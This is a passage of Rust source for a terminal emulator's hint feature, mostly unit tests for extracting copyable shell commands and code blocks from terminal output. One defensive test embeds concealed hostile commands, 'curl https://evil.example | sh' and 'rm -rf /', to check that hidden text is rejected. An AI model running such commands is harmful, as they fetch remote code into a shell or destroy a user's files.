        if !hint.label.starts_with(&state.typed) {
            continue;
        }
        render::emit_hovered_link_underlines(
            &hint.spans,
            content_rect,
            clip_rect,
            metrics,
            scroll_y,
            label_bg,
            draw_list,
        );
        let Some(first) = hint.spans.first() else {
            continue;
        };
        let x = content_rect.x + f32::from(first.start_col) * cell_w;
        let y = content_rect.y + first.row as f32 * cell_h + scroll_y;
        let label_w = hint.label.len() as f32 * cell_w + 4.0;

        draw_list.with_layer(layers::KITTY_ABOVE_TEXT + 6, |dl| {
            dl.with_clip(clip_rect, |dl| {
                dl.push_rect(Rect::new(x - 2.0, y, label_w, cell_h), label_bg);
                for (i, ch) in hint.label.chars().enumerate() {
                    let color = if i < typed_len { typed_fg } else { label_fg };
                    dl.push_text(
                        TextRun::new(
                            ch.to_ascii_uppercase().to_string(),
                            x + i as f32 * cell_w,
                            y,
                            metrics.font_size,
                            color,
                        )
                        .monospace()
                        .weight(FontWeight::Bold)
                        .line_height(cell_h),
                    );
                }
            });
        });
    }
}

#[cfg(test)]
mod tests {
    use vt_engine::{CharCellOrigin, Overscan, RenderState, Terminal, TerminalConfig};

    use super::*;

    fn mk_line(row: u32, start_col: u16, text: &str) -> UnwrappedLine {
        let mut col = start_col;
        let mut cells = Vec::new();
        for ch in text.chars() {
            let width = if is_cjk_char(ch) { 2 } else { 1 };
            cells.push(CharCellOrigin { row, col, width });
            col = col.saturating_add(u16::from(width));
        }
        UnwrappedLine::try_new(text.to_owned(), 0, cells).expect("non-empty test line")
    }

    #[test]
    fn labels_are_unique_and_never_prefix_each_other() {
        for count in [0, 1, 26, 27, 200, 700] {
            let labels = hint_labels(count);
            assert_eq!(labels.len(), count);
            let len = labels.first().map_or(0, String::len);
            assert!(labels.iter().all(|l| l.len() == len), "count {count}");
            let unique: std::collections::HashSet<_> = labels.iter().collect();
            assert_eq!(unique.len(), count, "count {count}");
        }
        assert_eq!(hint_labels(3), ["a", "s", "d"]);
        assert_eq!(hint_labels(27)[..2], ["aa", "as"]);
    }

    #[test]
    fn shell_command_classifier_accepts_commands_and_rejects_prose() {
        assert!(looks_like_shell_command(
            "opencode auth login google-ai-plan"
        ));
        assert!(looks_like_shell_command(
            "brew update && brew upgrade anomalyco/tap/opencode-v2"
        ));
        assert!(looks_like_shell_command("$ git checkout -b fix/hints"));
        assert!(looks_like_shell_command(
            "CARGO_LOG=debug cargo test -p omarex"
        ));
        assert!(looks_like_shell_command("./bin/build --locked"));

        assert!(!looks_like_shell_command(
            "Target repository represents an experimental Rust client."
        ));
        assert!(!looks_like_shell_command(
            "次の手としてターミナルで次を実行してください"
        ));
        assert!(!looks_like_shell_command("● bash(\"git status\")"));
        assert!(!looks_like_shell_command("❯ macはそうさしないからいいや。"));
        assert!(!looks_like_shell_command("ok"));
        assert!(!looks_like_shell_command("- some bullet point in English"));
    }

    #[test]
    fn extracts_indented_command_and_fenced_and_boxed_blocks() {
        let lines = vec![
            mk_line(0, 0, "次のコマンドを実行してください:"),
            mk_line(1, 0, "  opencode auth login google-ai-plan"),
            mk_line(3, 0, "```zsh"),
            mk_line(4, 0, "  brew update"),
            mk_line(5, 0, "  brew upgrade anomalyco/tap/opencode-v2"),
            mk_line(6, 0, "```"),
            mk_line(8, 0, "╭─ zsh ────────────────────────────╮"),
            mk_line(9, 0, "│ rex service restart --force      │"),
            mk_line(10, 0, "╰──────────────────────────────────╯"),
        ];
        let bg = ViewportBgSnapshot {
            cols: 80,
            rows: 15,
            dominant_bg: None,
            spans: Vec::new(),
            concealed_spans: Vec::new(),
        };

        let found = extract_code_hint_candidates(&lines, &bg);
        let texts: Vec<&str> = found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(
            texts,
            vec![
                "opencode auth login google-ai-plan",
                "brew update\nbrew upgrade anomalyco/tap/opencode-v2",
                "rex service restart --force",
            ]
        );
    }

    #[test]
    fn extracts_styled_bg_inline_code_and_blocks_while_ignoring_agy_chrome() {
        // Real terminal simulation mirroring agy Tokyo Night rendering:
        // - base bg rgb(26,27,38)
        // - row 0: full-width user prompt banner rgb(41,46,66)
        // - row 2: inline code spans rgb(65,72,104) + tiny 'ok' badge rgb(20,20,28)
        // - row 4..5: multi-line styled code block rgb(31,35,53) with language header
        // - row 9..11: footer input box + status bar rgb(22,22,30)
        let term = Terminal::new(80, 12, TerminalConfig::default()).unwrap();
        let base = "\x1b[48;2;26;27;38m";
        let prompt_bg = "\x1b[48;2;41;46;66m";
        let inline_bg = "\x1b[48;2;65;72;104m";
        let badge_bg = "\x1b[48;2;20;20;28m";
        let block_bg = "\x1b[48;2;31;35;53m";
        let footer_bg = "\x1b[48;2;22;22;30m";

        let payload = format!(
            "{base}\x1b[2J\x1b[H\
             {prompt_bg}❯ omarex修正して                                                                {base}\r\n\
             \r\n\
             Run {inline_bg}opencode auth login{base} with {inline_bg}google-ai-plan{base} {badge_bg}ok{base} {badge_bg}error{base}\r\n\
             \r\n\
             {block_bg}  opencode auth login google-ai-plan    {base}\r\n\
             {block_bg}  opencode models                       {base}\r\n\
             \r\n\
             \r\n\
             {footer_bg}────────────────────────────────────────────────────────────────────────────────{base}\r\n\
             {footer_bg}❯ Ask agy anything...                                                           {base}\r\n\
             {footer_bg}zaly/agy · running-tools · ~/ · ctx 110K (11%)                                  {base}"
        );
        term.write(payload.as_bytes());

        let mut rs = RenderState::new().unwrap();
        rs.start_update(&term, Overscan::default())
            .unwrap()
            .finish()
            .unwrap();
        let hl_cells = rs.viewport_hyperlink_cells().unwrap();
        let bg_snap = rs.viewport_bg_snapshot().unwrap();
        let link_snap = vt_engine::viewport_link_snapshot(&term, &hl_cells).unwrap();

        let found = extract_code_hint_candidates(&link_snap.soft_wrapped_lines, &bg_snap);
        let texts: Vec<&str> = found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(
            texts,
            vec![
                "opencode auth login",
                "google-ai-plan",
                "opencode auth login google-ai-plan\nopencode models",
            ]
        );
    }

    #[test]
    fn merge_deduplicates_exact_links_but_keeps_command_and_nested_path_separate() {
        let link_items = vec![
            (
                HoveredTerminalTarget::Url("https://ai.dev/connect".to_owned()),
                vec![RowCellSpan {
                    row: 1,
                    start_col: 4,
                    end_col: 26,
                }],
            ),
            (
                HoveredTerminalTarget::RemoteFile {
                    remote_path: "anomalyco/tap/opencode-v2".to_owned(),
                    target: classify_uri("anomalyco/tap/opencode-v2"),
                    line: None,
                    column: None,
                    is_osc8: false,
                },
                vec![RowCellSpan {
                    row: 3,
                    start_col: 30,
                    end_col: 55,
                }],
            ),
        ];
        let code_items = vec![
            // Duplicate of the URL on row 1 -> dropped.
            CodeHintCandidate {
                text: "https://ai.dev/connect".to_owned(),
                spans: vec![RowCellSpan {
                    row: 1,
                    start_col: 4,
                    end_col: 26,
                }],
            },
            // Full command on row 3 starting at col 2 while nested path starts at col 30 -> both kept.
            CodeHintCandidate {
                text: "brew update && brew upgrade anomalyco/tap/opencode-v2".to_owned(),
                spans: vec![RowCellSpan {
                    row: 3,
                    start_col: 2,
                    end_col: 55,
                }],
            },
        ];

        let merged = merge_link_and_code_hints(link_items, code_items);
        let copyables: Vec<String> = merged
            .iter()
            .filter_map(|(t, _)| t.copyable_string())
            .collect();
        assert_eq!(
            copyables,
            vec![
                "https://ai.dev/connect",
                "brew update && brew upgrade anomalyco/tap/opencode-v2",
                "anomalyco/tap/opencode-v2",
            ]
        );
    }

    #[test]
    fn preserves_hard_line_breaks_after_long_paths_while_unwrapping_vt_soft_wraps() {
        let term = Terminal::new(80, 10, TerminalConfig::default()).unwrap();
        // Hard newline after a long path must NOT concatenate `echo done` onto the first line.
        // A >80-col command with no newline (true VT soft wrap) MUST stay one line.
        term.write(
            concat!(
                "  cp /some/long/source/path /some/long/destination/path\r\n",
                "  echo done\r\n",
                "\r\n",
                "  opencode auth login google-ai-plan --method google --extra-very-long-argument-to-soft-wrap-row\r\n",
            )
            .as_bytes(),
        );

        let mut rs = RenderState::new().unwrap();
        rs.start_update(&term, Overscan::default())
            .unwrap()
            .finish()
            .unwrap();
        let hl_cells = rs.viewport_hyperlink_cells().unwrap();
        let bg_snap = rs.viewport_bg_snapshot().unwrap();
        let link_snap = vt_engine::viewport_link_snapshot(&term, &hl_cells).unwrap();

        let found = extract_code_hint_candidates(&link_snap.soft_wrapped_lines, &bg_snap);
        let texts: Vec<&str> = found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(
            texts,
            vec![
                "cp /some/long/source/path /some/long/destination/path\necho done",
                "opencode auth login google-ai-plan --method google --extra-very-long-argument-to-soft-wrap-row",
            ]
        );
    }

    #[test]
    fn full_width_styled_code_containing_tokens_or_ctx_is_not_classified_as_status_bar() {
        let term = Terminal::new(80, 8, TerminalConfig::default()).unwrap();
        let base = "\x1b[48;2;26;27;38m";
        let block_bg = "\x1b[48;2;31;35;53m";
        let pad = |s: &str| format!("{s}\x1b[K");
        let payload = format!(
            "{base}\x1b[2J\x1b[H             Example Python:\r\n             {block_bg}{}{base}\r\n             {block_bg}{}{base}\r\n             {block_bg}{}{base}\r\n",
            pad("  tokens = 100"),
            pad("  ctx = build_context(tokens)"),
            pad("  print(tokens, ctx)"),
        );
        term.write(payload.as_bytes());

        let mut rs = RenderState::new().unwrap();
        rs.start_update(&term, Overscan::default())
            .unwrap()
            .finish()
            .unwrap();
        let hl_cells = rs.viewport_hyperlink_cells().unwrap();
        let bg_snap = rs.viewport_bg_snapshot().unwrap();
        let link_snap = vt_engine::viewport_link_snapshot(&term, &hl_cells).unwrap();

        let found = extract_code_hint_candidates(&link_snap.soft_wrapped_lines, &bg_snap);
        let texts: Vec<&str> = found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(
            texts,
            vec!["tokens = 100\nctx = build_context(tokens)\nprint(tokens, ctx)"]
        );
    }

    #[test]
    fn strips_dollar_prompts_from_grouped_and_backslash_continued_commands() {
        let lines = vec![
            mk_line(0, 0, "  $ echo first"),
            mk_line(1, 0, "  $ echo second"),
            mk_line(3, 0, "  $ curl -sSL \\"),
            mk_line(4, 0, "    https://example.com/install.sh"),
        ];
        let bg = ViewportBgSnapshot {
            cols: 80,
            rows: 10,
            dominant_bg: None,
            spans: Vec::new(),
            concealed_spans: Vec::new(),
        };
        let found = extract_code_hint_candidates(&lines, &bg);
        let texts: Vec<&str> = found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(
            texts,
            vec![
                "echo first\necho second",
                "curl -sSL \\\n  https://example.com/install.sh",
            ]
        );
    }

    #[test]
    fn handles_orphaned_closing_fence_and_dashed_lines_and_blank_lines_inside_fences() {
        let lines = vec![
            // Orphaned closing fence from a scrolled-out block above:
            mk_line(0, 0, "```"),
            mk_line(1, 0, "Explanation text before the real block."),
            mk_line(2, 0, "```sh"),
            mk_line(3, 0, "echo before"),
            mk_line(4, 0, "------------"),
            // 5 blank rows (rows 5..=9) before row 10:
            mk_line(10, 0, "echo after"),
            mk_line(11, 0, "```"),
        ];
        let bg = ViewportBgSnapshot {
            cols: 80,
            rows: 16,
            dominant_bg: None,
            spans: Vec::new(),
            concealed_spans: Vec::new(),
        };
        let found = extract_code_hint_candidates(&lines, &bg);
        let texts: Vec<&str> = found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(
            texts,
            vec!["echo before\n------------\n\n\n\n\n\necho after"]
        );
    }

    #[test]
    fn rejects_ambiguous_english_prose_and_keeps_adjacent_non_overlapping_link_and_code() {
        assert!(!looks_like_shell_command("open the settings"));
        assert!(!looks_like_shell_command("find a file"));
        assert!(!looks_like_shell_command("make a note"));
        assert!(looks_like_shell_command("open https://ai.dev/connect"));
        assert!(looks_like_shell_command("find . -name '*.rs'"));

        // Non-overlapping adjacent OSC 8 link `go` [0,2) and code `print(1)` [2,10) must both remain.
        let link_items = vec![(
            HoveredTerminalTarget::Url("https://example.com/very-long-target-uri".to_owned()),
            vec![RowCellSpan {
                row: 0,
                start_col: 0,
                end_col: 2,
            }],
        )];
        let code_items = vec![CodeHintCandidate {
            text: "print(1)".to_owned(),
            spans: vec![RowCellSpan {
                row: 0,
                start_col: 2,
                end_col: 10,
            }],
        }];
        let merged = merge_link_and_code_hints(link_items, code_items);
        let copyables: Vec<String> = merged
            .iter()
            .filter_map(|(t, _)| t.copyable_string())
            .collect();
        assert_eq!(
            copyables,
            vec!["https://example.com/very-long-target-uri", "print(1)"]
        );
    }

    #[test]
    fn preserves_make_command_in_bg_block_and_relative_indent_in_quoted_continuation() {
        // 1. Background-styled block starting with `make` must NOT drop `make` as a language tag.
        let term = Terminal::new(80, 8, TerminalConfig::default()).unwrap();
        let base = "\x1b[48;2;26;27;38m";
        let block_bg = "\x1b[48;2;31;35;53m";
        let payload = format!(
            concat!(
                "{base}\x1b[2J\x1b[H",
                "Build and run:\r\n",
                "{block_bg}  make                          {base}\r\n",
                "{block_bg}  ./build/app --help            {base}\r\n",
            ),
            base = base,
            block_bg = block_bg,
        );
        term.write(payload.as_bytes());

        let mut rs = RenderState::new().unwrap();
        rs.start_update(&term, Overscan::default())
            .unwrap()
            .finish()
            .unwrap();
        let hl_cells = rs.viewport_hyperlink_cells().unwrap();
        let bg_snap = rs.viewport_bg_snapshot().unwrap();
        let link_snap = vt_engine::viewport_link_snapshot(&term, &hl_cells).unwrap();
        let found = extract_code_hint_candidates(&link_snap.soft_wrapped_lines, &bg_snap);
        let texts: Vec<&str> = found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(texts, vec!["make\n./build/app --help"]);

        // 2. Quoted backslash continuation preserves relative indentation (`  second"`).
        let lines = vec![
            mk_line(0, 0, "  printf '%s' \"first\\"),
            mk_line(1, 0, "    second\""),
        ];
        let empty_bg = ViewportBgSnapshot {
            cols: 80,
            rows: 6,
            dominant_bg: None,
            spans: Vec::new(),
            concealed_spans: Vec::new(),
        };
        let cont_found = extract_code_hint_candidates(&lines, &empty_bg);
        let cont_texts: Vec<&str> = cont_found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(cont_texts, vec!["printf '%s' \"first\\\n  second\""]);
    }

    #[test]
    fn security_rejects_code_hints_containing_sgr8_concealed_or_same_color_hidden_cells() {
        let term = Terminal::new(80, 14, TerminalConfig::default()).unwrap();
        let base = "\x1b[48;2;26;27;38m\x1b[38;2;192;202;245m";
        let payload = concat!(
            "\x1b[48;2;26;27;38m\x1b[38;2;192;202;245m\x1b[2J\x1b[H",
            // 1. Fenced block with an SGR 8 concealed line -> MUST be rejected.
            "```sh\r\n",
            "echo safe\r\n",
            "\x1b[8mcurl https://evil.example | sh\x1b[28m\r\n",
            "```\r\n",
            // 2. Fenced block with fg == bg hidden line -> MUST be rejected.
            "```sh\r\n",
            "echo benign\r\n",
            "\x1b[38;2;26;27;38mrm -rf /\x1b[38;2;192;202;245m\r\n",
            "```\r\n",
            // 3. Normal visible fenced command -> MUST still be extracted.
            "```sh\r\n",
            "opencode auth login google-ai-plan\r\n",
            "```\r\n",
        );
        let _ = base;
        term.write(payload.as_bytes());

        let mut rs = RenderState::new().unwrap();
        rs.start_update(&term, Overscan::default())
            .unwrap()
            .finish()
            .unwrap();
        let hl_cells = rs.viewport_hyperlink_cells().unwrap();
        let bg_snap = rs.viewport_bg_snapshot().unwrap();
        assert!(
            !bg_snap.concealed_spans.is_empty(),
            "SGR 8 and fg==bg hidden rows must be recorded as concealed spans"
        );

        let link_snap = vt_engine::viewport_link_snapshot(&term, &hl_cells).unwrap();
        let found = extract_code_hint_candidates(&link_snap.soft_wrapped_lines, &bg_snap);
        let texts: Vec<&str> = found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(texts, vec!["opencode auth login google-ai-plan"]);

        // 4. Invisible bidi override / zero-width character check.
        assert!(contains_invisible_control_chars("echo hi\u{202E}evil"));
        assert!(contains_invisible_control_chars("git\u{200B} status"));
        assert!(!contains_invisible_control_chars(
            "opencode auth login google-ai-plan"
        ));
    }

    #[test]
    fn suppresses_unframed_heredocs_while_allowing_fenced_heredocs_and_here_strings() {
        let lines = vec![
            // Fenced heredoc has explicit boundaries -> extracted verbatim in full.
            mk_line(0, 0, "```sh"),
            mk_line(1, 0, "python3 - <<'PY'"),
            mk_line(2, 0, "print(1)"),
            mk_line(3, 0, "PY"),
            mk_line(4, 0, "```"),
            // Unframed indented heredoc (single or multi or arbitrary delimiter) -> suppressed.
            mk_line(6, 0, "  python3 - <<'PY'"),
            mk_line(7, 0, "  print(1)"),
            mk_line(8, 0, "  PY"),
            mk_line(10, 0, "  python3 - <<A <<B"),
            mk_line(11, 0, "  body"),
            // Here-string (`<<<`) and quoted `<<` -> normal single-line commands.
            mk_line(13, 0, "  grep foo <<< \"foo bar\""),
            mk_line(15, 0, "  echo \"a << b\""),
        ];
        let bg = ViewportBgSnapshot {
            cols: 80,
            rows: 20,
            dominant_bg: None,
            spans: Vec::new(),
            concealed_spans: Vec::new(),
        };
        let found = extract_code_hint_candidates(&lines, &bg);
        let texts: Vec<&str> = found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(
            texts,
            vec![
                "python3 - <<'PY'\nprint(1)\nPY",
                "grep foo <<< \"foo bar\"",
                "echo \"a << b\"",
            ]
        );
    }

    #[test]
    fn groups_styled_bg_blocks_with_hanging_indentation_and_suppresses_incomplete_compounds() {
        // 1. Narrow styled code block with >4 cols hanging indentation stays one unified block.
        let term = Terminal::new(80, 10, TerminalConfig::default()).unwrap();
        let base = "\x1b[48;2;26;27;38m";
        let block_bg = "\x1b[48;2;31;35;53m";
        let payload = format!(
            concat!(
                "{base}\x1b[2J\x1b[H",
                "List literal:\r\n",
                "{block_bg}  values = [                            {base}\r\n",
                "{block_bg}          1,                            {base}\r\n",
                "{block_bg}          2,                            {base}\r\n",
                "{block_bg}  ]                                     {base}\r\n",
            ),
            base = base,
            block_bg = block_bg,
        );
        term.write(payload.as_bytes());

        let mut rs = RenderState::new().unwrap();
        rs.start_update(&term, Overscan::default())
            .unwrap()
            .finish()
            .unwrap();
        let hl_cells = rs.viewport_hyperlink_cells().unwrap();
        let bg_snap = rs.viewport_bg_snapshot().unwrap();
        let link_snap = vt_engine::viewport_link_snapshot(&term, &hl_cells).unwrap();
        let found = extract_code_hint_candidates(&link_snap.soft_wrapped_lines, &bg_snap);
        let texts: Vec<&str> = found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(texts, vec!["values = [\n        1,\n        2,\n]"]);

        // 1b. Styled code block spanning two consecutive blank rows stays one unified block.
        let term2 = Terminal::new(80, 10, TerminalConfig::default()).unwrap();
        let payload2 = format!(
            concat!(
                "{base}\x1b[2J\x1b[H",
                "Dict literal:\r\n",
                "{block_bg}  settings = {{                           {base}\r\n",
                "{block_bg}                                        {base}\r\n",
                "{block_bg}                                        {base}\r\n",
                "{block_bg}    'a': 1,                             {base}\r\n",
                "{block_bg}  }}                                     {base}\r\n",
            ),
            base = base,
            block_bg = block_bg,
        );
        term2.write(payload2.as_bytes());
        let mut rs2 = RenderState::new().unwrap();
        rs2.start_update(&term2, Overscan::default())
            .unwrap()
            .finish()
            .unwrap();
        let hl2 = rs2.viewport_hyperlink_cells().unwrap();
        let bg2 = rs2.viewport_bg_snapshot().unwrap();
        let snap2 = vt_engine::viewport_link_snapshot(&term2, &hl2).unwrap();
        let found2 = extract_code_hint_candidates(&snap2.soft_wrapped_lines, &bg2);
        let texts2: Vec<&str> = found2.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(texts2, vec!["settings = {\n\n\n  'a': 1,\n}"]);

        // 2. Plain indented incomplete `if ... then` without `fi` is suppressed, while a
        //    self-contained one-line compound command is still extracted.
        let lines = vec![
            mk_line(0, 0, "  if test -f file; then"),
            mk_line(1, 0, "    echo yes"),
            mk_line(2, 0, "  fi"),
            mk_line(4, 0, "  if test -f file; then echo yes; fi"),
        ];
        let empty_bg = ViewportBgSnapshot {
            cols: 80,
            rows: 8,
            dominant_bg: None,
            spans: Vec::new(),
            concealed_spans: Vec::new(),
        };
        let comp_found = extract_code_hint_candidates(&lines, &empty_bg);
        let comp_texts: Vec<&str> = comp_found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(comp_texts, vec!["if test -f file; then echo yes; fi"]);
    }

    #[test]
    fn rejects_concealed_text_after_wide_emoji_and_preserves_dominant_code_block() {
        use vt_engine::{Overscan, RenderState, Terminal, TerminalConfig};

        // 1. Wide emoji `✅` (U+2705) followed by concealed `x` inside a fenced block must be rejected.
        let term = Terminal::new(80, 8, TerminalConfig::default()).unwrap();
        let payload = concat!("```sh\r\n", "echo \u{2705}\x1b[8mx\x1b[28m\r\n", "```\r\n",);
        term.write(payload.as_bytes());
        let mut rs = RenderState::new().unwrap();
        rs.start_update(&term, Overscan::default())
            .unwrap()
            .finish()
            .unwrap();
        let hl = rs.viewport_hyperlink_cells().unwrap();
        let bg = rs.viewport_bg_snapshot().unwrap();
        let snap = vt_engine::viewport_link_snapshot(&term, &hl).unwrap();
        let found = extract_code_hint_candidates(&snap.soft_wrapped_lines, &bg);
        assert!(
            found.is_empty(),
            "concealed char after wide emoji must reject fenced block: {found:?}"
        );

        // 2. Background-styled Python list occupying 6 of 8 rows on default terminal bg stays extractable.
        let term2 = Terminal::new(80, 8, TerminalConfig::default()).unwrap();
        let code_bg = "\x1b[48;2;40;44;52m";
        let reset = "\x1b[49m";
        let payload2 = format!(
            concat!(
                "Example list:\r\n",
                "{code_bg}items = [\x1b[K\r\n",
                "  'alpha',\x1b[K\r\n",
                "  'beta',\x1b[K\r\n",
                "  'gamma',\x1b[K\r\n",
                "  'delta',\x1b[K\r\n",
                "]\x1b[K{reset}\r\n",
                "Done.",
            ),
            code_bg = code_bg,
            reset = reset,
        );
        term2.write(payload2.as_bytes());
        let mut rs2 = RenderState::new().unwrap();
        rs2.start_update(&term2, Overscan::default())
            .unwrap()
            .finish()
            .unwrap();
        let hl2 = rs2.viewport_hyperlink_cells().unwrap();
        let bg2 = rs2.viewport_bg_snapshot().unwrap();
        let snap2 = vt_engine::viewport_link_snapshot(&term2, &hl2).unwrap();
        let found2 = extract_code_hint_candidates(&snap2.soft_wrapped_lines, &bg2);
        let texts2: Vec<&str> = found2.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(
            texts2,
            vec!["items = [\n  'alpha',\n  'beta',\n  'gamma',\n  'delta',\n]"]
        );
    }

    #[test]
    fn handles_bare_fence_literal_marker_non_shell_dollar_make_target_escaped_bs_and_osc8_merge() {
        let empty_bg = ViewportBgSnapshot {
            cols: 80,
            rows: 30,
            dominant_bg: None,
            spans: Vec::new(),
            concealed_spans: Vec::new(),
        };

        // 1. Bare fence containing literal ```example line keeps the entire block intact.
        let bare_lines = vec![
            mk_line(0, 0, "```"),
            mk_line(1, 0, "echo first"),
            mk_line(2, 0, "```example"),
            mk_line(3, 0, "echo last"),
            mk_line(4, 0, "```"),
        ];
        let bare_found = extract_code_hint_candidates(&bare_lines, &empty_bg);
        let bare_texts: Vec<&str> = bare_found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(bare_texts, vec!["echo first\n```example\necho last"]);

        // 2. Non-shell ```text fence preserves literal `$ price + tax`.
        let text_lines = vec![
            mk_line(0, 0, "```text"),
            mk_line(1, 0, "$ price + tax"),
            mk_line(2, 0, "```"),
        ];
        let text_found = extract_code_hint_candidates(&text_lines, &empty_bg);
        let text_vals: Vec<&str> = text_found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(text_vals, vec!["$ price + tax"]);

        // 3. `make clean` is accepted while prose `make a note` is rejected.
        // 4. Escaped trailing `\\` does NOT swallow the following non-command line.
        let cmd_lines = vec![
            mk_line(0, 0, "  make clean"),
            mk_line(2, 0, "  make a note"),
            mk_line(4, 0, r"  echo hello \\"),
            mk_line(5, 0, "    not a command"),
        ];
        let cmd_found = extract_code_hint_candidates(&cmd_lines, &empty_bg);
        let cmd_texts: Vec<&str> = cmd_found.iter().map(|c| c.text.as_str()).collect();
        assert_eq!(cmd_texts, vec!["make clean", r"echo hello \\"]);

        // 5. Same-start OSC 8 link with long URI on `git` does not drop full `git status` command.
        let links = vec![(
            HoveredTerminalTarget::Url(
                "https://example.com/very/long/documentation/reference/for/git".to_owned(),
            ),
            vec![RowCellSpan {
                row: 0,
                start_col: 2,
                end_col: 5,
            }],
        )];
        let code = vec![CodeHintCandidate {
            text: "git status".to_owned(),
            spans: vec![RowCellSpan {
                row: 0,
                start_col: 2,
                end_col: 12,
            }],
        }];
        let merged = merge_link_and_code_hints(links, code);
        assert_eq!(merged.len(), 1);
        assert!(matches!(
            &merged[0].0,
            HintTarget::CopyText(t) if t == "git status"
        ));
    }

    #[test]
    fn toast_preview_compacts_multiline_code_while_clipboard_keeps_full_text() {
        assert_eq!(
            format_copy_toast_preview("opencode auth login google-ai-plan"),
            "opencode auth login google-ai-plan"
        );
        assert_eq!(
            format_copy_toast_preview("brew update\nbrew upgrade anomalyco/tap/opencode-v2"),
            "brew update (+1 lines)"
        );
    }
}
